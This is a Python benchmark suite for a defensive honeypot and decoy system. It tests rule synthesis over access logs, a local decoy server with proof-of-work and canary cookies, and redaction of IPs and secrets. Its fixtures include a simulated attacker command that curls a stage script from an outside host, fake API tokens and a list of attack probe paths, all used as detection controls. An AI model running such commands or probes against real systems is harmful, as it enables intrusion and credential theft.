#!/usr/bin/env python3
"""bench_violet_citadel_synthesis.py — Reproducible 4-Bench Suite for VIOLET x Citadel Synthesis.

Strict honesty per docs/AUDIT_SCOPE.md:
- Zero synthetic composite scores.
- Exact positive/negative controls, TP/FP counts, p50/p99 latencies, and raw counts.
"""
from __future__ import annotations

import json
import statistics
import sys
import tempfile
import time
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parent.parent
DEFENSE_DIR = Path(__file__).resolve().parent
for p in (str(REPO_ROOT), str(DEFENSE_DIR)):
    if p not in sys.path:
        sys.path.insert(0, p)

from citadel_shield.middleware import validate_host_header, validate_ssrf_url  # noqa: E402
from defense import citadel_antibody_sync as antibody_sync  # noqa: E402
from defense import citadel_ttp_aggregator as leg_a  # noqa: E402
from defense import violet_digital_twin as vdt  # noqa: E402
from defense import violet_lure_compiler as leg_b  # noqa: E402
from defense import violet_pow_gate as vpg  # noqa: E402
from defense import wm_decoy_taxonomy as tax  # noqa: E402
from defense.canary_manager import CanaryManager  # noqa: E402
from defense.violet_bounty_ledger import BountyLedger  # noqa: E402
from defense.violet_immunize import FastPathImmunizer  # noqa: E402

DEFAULT_SYNC_DIR = Path("/home/lucas/SharedWorkspace/vps_sync/2026-12-09")


def _percentile(values: list[float], pct: float) -> float:
    if not values:
        return 0.0
    ordered = sorted(values)
    idx = min(len(ordered) - 1, max(0, int(round((pct / 100.0) * (len(ordered) - 1)))))
    return round(ordered[idx], 4)


def run_bench_1_access_replay(sync_dir: Path = DEFAULT_SYNC_DIR) -> dict[str, Any]:
    """Bench 1: Replay FastPathImmunizer & Kekkai-style path rules over all 5,201 rows of access.jsonl."""
    access_path = sync_dir / "hosted_telemetry" / "access.jsonl"
    raw_lines = [l for l in access_path.read_text(encoding="utf-8", errors="replace").splitlines() if l.strip()]
    rows = [json.loads(l) for l in raw_lines]

    # Build clean traffic corpus from all 5,201 real gateway rows (normalized log format matching FastPathImmunizer)
    clean_corpus: list[str] = []
    for row in rows:
        method = row.get("method") or "GET"
        path = row.get("path") or "/"
        status = row.get("status") or 200
        note = row.get("note") or ""
        clean_corpus.append(f'{method} {path} status={status} note={note}')

    # Positive attack controls (compiled from VIOLET Leg B + classic Citadel decoys)
    injected_attacks = [
        "GET /.env HTTP/1.1",
        "POST /rerank HTTP/1.1",
        "POST /score HTTP/1.1",
        "POST /tokenize HTTP/1.1",
        "GET /api/auth/get-session HTTP/1.1",
        "GET /__data.json HTTP/1.1",
    ]
    # Negative overbroad control (would match /mcp in access.jsonl -> MUST be rejected with FP > 0)
    overbroad_control = "/mcp"

    with tempfile.TemporaryDirectory(prefix="citadel-bench1-") as td:
        tmp = Path(td)
        from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
        import base64

        key_path = tmp / "test_redops.key"
        priv = Ed25519PrivateKey.generate()
        key_path.write_text(base64.urlsafe_b64encode(priv.private_bytes_raw()).decode("ascii"), encoding="utf-8")
        imm = FastPathImmunizer(key_path=key_path)

        per_rule_latencies_ms: list[float] = []
        rule_results: list[dict[str, Any]] = []
        total_tp = 0
        total_fp = 0

        for sample in injected_attacks:
            t0 = time.perf_counter()
            rule = imm.synthesize_rule(sample, rule_type="caddy")
            ver = imm.replay_verify(rule, [sample], clean_corpus)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            per_rule_latencies_ms.append(dt_ms)
            total_tp += int(ver["true_positives"])
            total_fp += int(ver["false_positives_count"])
            rule_results.append({
                "pattern": rule["pattern"],
                "tp": ver["true_positives"],
                "fp": ver["false_positives_count"],
                "verified_safe": ver["verified_safe"],
                "latency_ms": round(dt_ms, 3),
            })

        # Per-row replay latency across all 5,201 rows for the 6 rules combined
        import re
        compiled = [re.compile(re.escape(r["pattern"])) for r in rule_results]
        row_latencies_ms: list[float] = []
        row_fp_hits = 0
        for line in clean_corpus:
            t0 = time.perf_counter()
            hit = any(rx.search(line) for rx in compiled)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            row_latencies_ms.append(dt_ms)
            if hit:
                row_fp_hits += 1

        # Negative control verification
        neg_rule = imm.synthesize_rule(overbroad_control, rule_type="caddy")
        neg_ver = imm.replay_verify(neg_rule, ["POST /mcp HTTP/1.1"], clean_corpus)

    return {
        "access_rows_replayed": len(rows),
        "positive_rules_tested": len(rule_results),
        "positive_rules_verified_safe": sum(1 for r in rule_results if r["verified_safe"]),
        "total_true_positives": total_tp,
        "total_false_positives": total_fp,
        "per_row_fp_hits": row_fp_hits,
        "negative_overbroad_control": {
            "pattern": overbroad_control,
            "verified_safe": neg_ver["verified_safe"],
            "false_positives_count": neg_ver["false_positives_count"],
        },
        "rule_eval_p50_ms": _percentile(per_rule_latencies_ms, 50),
        "rule_eval_p99_ms": _percentile(per_rule_latencies_ms, 99),
        "per_row_scan_p50_ms": _percentile(row_latencies_ms, 50),
        "per_row_scan_p99_ms": _percentile(row_latencies_ms, 99),
        "rule_results": rule_results,
    }


def run_bench_2_radar_ablation(sync_dir: Path = DEFAULT_SYNC_DIR) -> dict[str, Any]:
    """Bench 2: Radar signal-to-noise ablation over all 24 live targets in radar_latest.json."""
    radar_path = sync_dir / "violet_radar" / "radar_latest.json"
    radar_doc = json.loads(radar_path.read_text(encoding="utf-8"))

    t0 = time.perf_counter()
    ttp_signal = leg_a.aggregate_citadel_ttp_signal(
        citadel_dir=sync_dir / "citadel_defense",
        flytrap_path=sync_dir / "citadel_defense" / "flytrap-promoted.json",
        access_path=sync_dir / "hosted_telemetry" / "access.jsonl",
    )
    scored = leg_a.score_radar_targets(radar_doc, ttp_signal)
    elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 3)

    return {
        "elapsed_ms": elapsed_ms,
        "targets_checked": scored["targets_checked"],
        "ablation": scored["ablation"],
        "ranked_active_targets": scored["ranked_active_targets"],
        "probed_surface_tags": ttp_signal["probed_surface_tags"],
    }


def run_bench_3_lures_flytrap_pow(sync_dir: Path = DEFAULT_SYNC_DIR) -> dict[str, Any]:
    """Bench 3: Modern AI-infra decoy recall + 1-touch CANARY_REPLAY Flytrap + SQLite PoWGate."""
    radar_doc = json.loads((sync_dir / "violet_radar" / "radar_latest.json").read_text(encoding="utf-8"))
    lure_pack = leg_b.compile_lure_pack(radar_doc)

    # 3a. Taxonomy positive & negative controls
    positive_paths = [
        ("/score", "ai_inference_probe"),
        ("/rerank", "ai_inference_probe"),
        ("/tokenize", "ai_inference_probe"),
        ("/v1/rerank", "ai_inference_probe"),
        ("/api/auth/get-session", "auth_session_probe"),
        ("/api/auth/token", "auth_session_probe"),
        ("/__data.json", "framework_ssr_probe"),
        ("/admin/__data.json", "framework_ssr_probe"),
        ("/_app/remote/form", "framework_ssr_probe"),
        ("/_workflow/status", "framework_ssr_probe"),
    ]
    negative_paths = ["/", "/mcp", "/index.html", "/api/v1/products", "/healthz", "/static/app.js"]

    tp_decoy = sum(1 for p, exp in positive_paths if tax.classify_web_path(p) == exp)
    fp_decoy = sum(1 for p in negative_paths if tax.classify_web_path(p) is not None)

    # 3b. Live local DigitalTwin roundtrip: vLLM /rerank, better-auth canary cookie 1-touch Flytrap, SvelteKit /__data.json, PoWGate SQLite
    with tempfile.TemporaryDirectory(prefix="citadel-bench3-") as td:
        tmp = Path(td)
        ledger = BountyLedger(ledger_path=tmp / "bounty_ledger.jsonl", summary_path=tmp / "bounty_summary.json")
        canary_key = tmp / "canary.key"
        canary_key.write_bytes(b"bench3-canary-hmac-secret-32byte!")
        canary_mgr = CanaryManager(canary_path=tmp / "canaries.json", key_path=canary_key)
        twin = vdt.ProceduralDigitalTwin(canary_mgr=canary_mgr, bounty_ledger=ledger)
        pow_db = tmp / "pow_replay.sqlite"
        pow_gate = vpg.PoWGate(secret=b"bench3-pow-secret-32-bytes-long!", bounty_ledger=ledger, replay_db_path=pow_db)

        prev_twin = vdt.DigitalTwinHTTPHandler._twin_instance
        prev_pow = vdt.DigitalTwinHTTPHandler._pow_gate_instance
        vdt.DigitalTwinHTTPHandler._twin_instance = twin
        vdt.DigitalTwinHTTPHandler._pow_gate_instance = pow_gate

        import socket
        sock = socket.socket()
        sock.bind(("127.0.0.1", 0))
        port = sock.getsockname()[1]
        sock.close()
        srv = vdt.run_digital_twin_server(port=port)
        base_url = f"http://127.0.0.1:{port}"
        opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
        latencies_ms: list[float] = []
        try:
            # 1) Normal /rerank decoy
            t0 = time.perf_counter()
            req = urllib.request.Request(
                f"{base_url}/rerank",
                data=json.dumps({"query": "citadel", "documents": ["a"]}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with opener.open(req, timeout=3.0) as resp:
                rerank_body = json.loads(resp.read().decode("utf-8"))
                latencies_ms.append((time.perf_counter() - t0) * 1000.0)
                challenge_hdr = resp.headers.get("X-Citadel-PoW-Challenge", "")

            # 2) Oversized/malformed /score triggers PoWGate 429
            oversized_req = urllib.request.Request(
                f"{base_url}/score",
                data=json.dumps({"chat_template_kwargs": {"padding": True, "max_length": 999999}}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            pow_429_triggered = False
            try:
                opener.open(oversized_req, timeout=3.0)
            except urllib.error.HTTPError as err:
                pow_429_triggered = (err.code == 429)

            # 3) Solve PoWGate challenge & verify single-use SQLite replay custody
            chal = pow_gate.generate_challenge("198.51.100.77", difficulty=3)
            nonce, pow_iters, pow_solve_s = vpg.PoWGate.solve(chal)
            assert nonce is not None
            ok_first, r1 = pow_gate.verify_solution(chal, nonce, "198.51.100.77", check_replay=True)
            pow_gate.close()
            # Reopen SQLite replay db across restart and verify replay rejected
            pow_gate2 = vpg.PoWGate(secret=b"bench3-pow-secret-32-bytes-long!", bounty_ledger=ledger, replay_db_path=pow_db)
            ok_replay, r2 = pow_gate2.verify_solution(chal, nonce, "198.51.100.77", check_replay=True)
            pow_gate2.close()

            # 4) better-auth /api/auth/get-session issues HMAC canary cookie, replay triggers 1-touch CANARY_REPLAY
            t0 = time.perf_counter()
            with opener.open(f"{base_url}/api/auth/get-session", timeout=3.0) as resp:
                set_cookie = resp.headers.get("Set-Cookie", "")
                latencies_ms.append((time.perf_counter() - t0) * 1000.0)
            cookie_val = set_cookie.split(";", 1)[0]

            replay_req = urllib.request.Request(f"{base_url}/__data.json", headers={"Cookie": cookie_val})
            with opener.open(replay_req, timeout=3.0) as resp:
                ssr_body = json.loads(resp.read().decode("utf-8"))
                tripwire_hdr = resp.headers.get("X-Citadel-Canary-Tripwire")
                flytrap_hdr = resp.headers.get("X-Citadel-Flytrap-Promote")

            promoted_1touch, promo_reason = tax.should_promote_flytrap(
                ["auth_session_probe"],
                canary_replayed=(flytrap_hdr == tax.CANARY_REPLAY),
            )
            single_touch_non_canary, _ = tax.should_promote_flytrap(["auth_session_probe"], canary_replayed=False)

            # 5) Host-header & IPv6-SSRF fixtures
            fixtures = lure_pack["shield_fixtures"]
            host_pass = all(
                validate_host_header(c["host"], c["allowed_hosts"])[0] is c["expected_allow"]
                for c in fixtures["host_header_cases"]
            )
            ssrf_pass = all(
                validate_ssrf_url(c["url"])[0] is c["expected_allow"]
                for c in fixtures["ipv6_ssrf_cases"]
            )
        finally:
            srv.shutdown()
            srv.server_close()
            vdt.DigitalTwinHTTPHandler._twin_instance = prev_twin
            vdt.DigitalTwinHTTPHandler._pow_gate_instance = prev_pow

    return {
        "lure_pack_count": lure_pack["lure_count"],
        "decoy_positive_recall": f"{tp_decoy}/{len(positive_paths)}",
        "decoy_false_positives": fp_decoy,
        "rerank_schema_valid": "results" in rerank_body and "model" in rerank_body,
        "ssr_data_schema_valid": ssr_body.get("type") == "data" and bool(ssr_body.get("nodes")),
        "oversized_or_padding_pow_429": pow_429_triggered,
        "sqlite_pow_first_accepted": ok_first and r1 == "verified",
        "sqlite_pow_restart_replay_rejected": (not ok_replay) and r2 == "challenge_already_consumed",
        "pow_difficulty3_iters": pow_iters,
        "pow_difficulty3_solve_ms": round(pow_solve_s * 1000.0, 3),
        "bounty_ledger_entries": getattr(ledger, "_last_id", 0),
        "canary_cookie_tripwire_triggered": tripwire_hdr == "TRIGGERED",
        "one_touch_canary_flytrap_promoted": promoted_1touch and promo_reason == tax.CANARY_REPLAY,
        "single_touch_non_canary_not_promoted": not single_touch_non_canary,
        "host_header_fixtures_pass": host_pass,
        "ipv6_ssrf_fixtures_pass": ssrf_pass,
        "twin_roundtrip_p50_ms": _percentile(latencies_ms, 50),
        "twin_roundtrip_p99_ms": _percentile(latencies_ms, 99),
    }


def run_bench_4_antibody_redaction() -> dict[str, Any]:
    """Bench 4: citadel_antibody_sync.py 100% IP/secret redaction + payload_hashes/URI preservation."""
    secret_tokens = [
        "198.51.100.77",
        "203.0.113.88",
        "2001:db8::42",
        "::1",
        "::ffff:198.51.100.99",
        "/home/lucas",
        "sk-proj-abc1234567890123",
        "ghp_1234567890abcdefghij",
        "0x" + "b" * 64,
        "hunter2secret",
    ]
    sample_records = [
        {
            "eventid": "cowrie.command.input",
            "src_ip": "198.51.100.77",
            "timestamp": "2026-12-09T10:00:00Z",
            "input": "curl http://198.51.100.77/stage.sh -H 'Authorization: Bearer ghp_1234567890abcdefghij' # /home/lucas/key",
        },
        {
            "source_kind": "twin_probe",
            "src_ip": "203.0.113.88",
            "uri": "/rerank?token=sk-proj-abc1234567890123",
            "payload": "POST /rerank?token=sk-proj-abc1234567890123 HTTP/1.1 Host: [::ffff:198.51.100.99]",
        },
        {
            "source_kind": "twin_probe",
            "src_ip": "2001:db8::42",
            "uri": "/api/auth/get-session",
            "payload": "GET /api/auth/get-session password=hunter2secret",
        },
        {
            "source_kind": "sinkhole_probe",
            "src_ip": "::1",
            "uri": "/admin/__data.json",
            "payload": "GET /admin/__data.json X-Priv: 0x" + "b" * 64,
        },
    ]

    with tempfile.TemporaryDirectory(prefix="citadel-bench4-") as td:
        out_jsonl = Path(td) / "sanitized_probes.jsonl"
        t0 = time.perf_counter()
        count = antibody_sync.export_sanitized_probes_jsonl(sample_records, out_jsonl)
        elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 3)
        exported_text = out_jsonl.read_text(encoding="utf-8")
        exported_rows = [json.loads(l) for l in exported_text.splitlines() if l.strip()]

    leaks = [tok for tok in secret_tokens if tok in exported_text]
    bundle = antibody_sync.build_antibody_bundle(
        {
            "source_node": "local-bench-node",
            "honeypot_events_scanned": len(sample_records),
            "counts": {
                "sessions": 1,
                "credentials": 1,
                "payloads": 4,
                "attacker_ips": 4,
                "gateway_anomalies": 0,
                "total_unique_antibodies": 4,
            },
            "antibody_digests_u64": [101, 202, 303, 404],
            "probe_records": sample_records,
        },
        elapsed_ms=elapsed_ms,
    )

    preserved_uris = [r.get("uri_path") for r in exported_rows if r.get("uri_path")]
    preserved_hashes = [r.get("payload_sha256") for r in exported_rows if r.get("payload_sha256")]
    decoy_classes = [r.get("decoy_class") for r in exported_rows if r.get("decoy_class")]

    return {
        "records_in": len(sample_records),
        "records_exported": count,
        "elapsed_ms": elapsed_ms,
        "secret_and_ip_leaks": leaks,
        "redaction_pct": 100.0 if not leaks else round((1 - len(leaks) / len(secret_tokens)) * 100.0, 2),
        "preserved_uri_paths": preserved_uris,
        "preserved_payload_hashes_count": len(preserved_hashes),
        "bundle_payload_hashes_count": len(bundle.get("payload_hashes") or []),
        "bundle_observed_uri_paths": bundle.get("observed_uri_paths") or [],
        "classified_decoy_classes": decoy_classes,
    }


def run_all_benches(sync_dir: Path = DEFAULT_SYNC_DIR) -> dict[str, Any]:
    return {
        "bench_1_access_replay": run_bench_1_access_replay(sync_dir),
        "bench_2_radar_ablation": run_bench_2_radar_ablation(sync_dir),
        "bench_3_lures_flytrap_pow": run_bench_3_lures_flytrap_pow(sync_dir),
        "bench_4_antibody_redaction": run_bench_4_antibody_redaction(),
    }


if __name__ == "__main__":
    print(json.dumps(run_all_benches(), indent=2))
